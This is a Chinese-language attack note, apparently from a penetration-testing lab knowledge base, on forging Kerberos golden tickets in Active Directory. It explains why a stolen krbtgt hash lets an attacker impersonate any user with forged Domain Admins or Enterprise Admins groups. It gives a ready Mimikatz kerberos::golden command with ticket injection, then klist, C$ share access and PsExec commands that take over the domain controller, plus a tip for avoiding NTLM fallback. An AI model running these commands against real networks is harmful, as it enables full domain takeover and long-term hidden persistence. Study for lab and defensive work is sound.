# 💥 Kerberos 黃金票據攻擊 (golden-ticket)

本文件說明 Active Directory 環境中，利用網域金鑰分發中心帳戶 `krbtgt` 的 NTLM Hash 偽造 Kerberos 票據授予票據（TGT），進行全域最高特權持久化控制的手法與利用流程。

---

## 🔍 漏洞成因與原理

在 Active Directory 網域中，**`krbtgt`** 帳號是金鑰發放中心 (KDC) 用來加密與簽署所有 **票據授予票據 (TGT, Ticket Granting Ticket)** 的關鍵帳號。

當攻擊者成功攻陷網域控制器並獲取了 `krbtgt` 帳號的 NTLM Hash（或 AES 金鑰）時，便具備了自行扮演 KDC 的能力：
- **偽造任意使用者**：可偽造網域中存在的任何帳號（如 `Administrator`），甚至是虛構的帳戶名稱。
- **自定義特權 (PAC)**：在偽造 TGT 時，可直接在特權屬性憑證 (PAC) 中寫入 `Domain Admins` (SID -512)、`Enterprise Admins` (SID -519) 或 `Schema Admins` (SID -518) 的群組成員資格。
- **極長有效期限**：預設由 DC 簽發的 TGT 有效期通常為 10 小時，但攻擊者偽造的黃金票據可自訂有效期為 **10 年或更長**。
- **免密碼存取**：即使網域內所有使用者的密碼全部被重設，只要 `krbtgt` 的密碼未被重設（需重設兩次以覆蓋歷程），黃金票據便持續有效。

---

## 🛠️ 常見利用與繞過技巧

### 1. 偽造黃金票據的必要條件
1. **Domain FQDN**（例如 `corp.com`）
2. **Domain SID**（例如 `S-1-5-21-1987370270-658905905-1781884369`）
3. **`krbtgt` 帳戶之 NTLM Hash**（例如從 DCSync 或 NTDS.dit 提取出的 Hash）
4. **目標使用者名稱**（通常設定為 `Administrator`）

### 2. 使用 Mimikatz 鍛造並注入黃金票據
在取得上述條件後，於目標主機執行 Mimikatz：
```powershell
# 偽造黃金票據並直接寫入記憶體 (/ptt)
kerberos::golden /user:Administrator /domain:corp.com /sid:S-1-5-21-1987370270-658905905-1781884369 /krbtgt:1693c6cefafffc7af11ef34d1c788f47 /id:500 /ptt
```

### 3. 驗證與利用
注入完成後，確認已成功獲得具有全域網域管理員特權的 TGT：
```cmd
:: 檢查記憶體中的 Kerberos TGT
klist

:: 存取網域控制器 C$ 共享
dir \\DC1.corp.com\C$

:: 透過 PsExec 橫向接管網域控制器
.\PsExec.exe \\DC1.corp.com cmd
```
> [!WARNING]
> 連線時請務必指定完整網域名稱（FQDN 如 `DC1.corp.com`），若使用 IP 連線將退回 NTLM 驗證導致存取被拒。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 橫向移動]]（透過快照或 DCSync 取得網域核心 `krbtgt` 的 NTLM Hash 後，利用 Mimikatz 鍛造黃金票據注入目前進程，直接以偽造的 Enterprise Admins 權限接管網域控制器 `DC1` 實現終極持久化）。
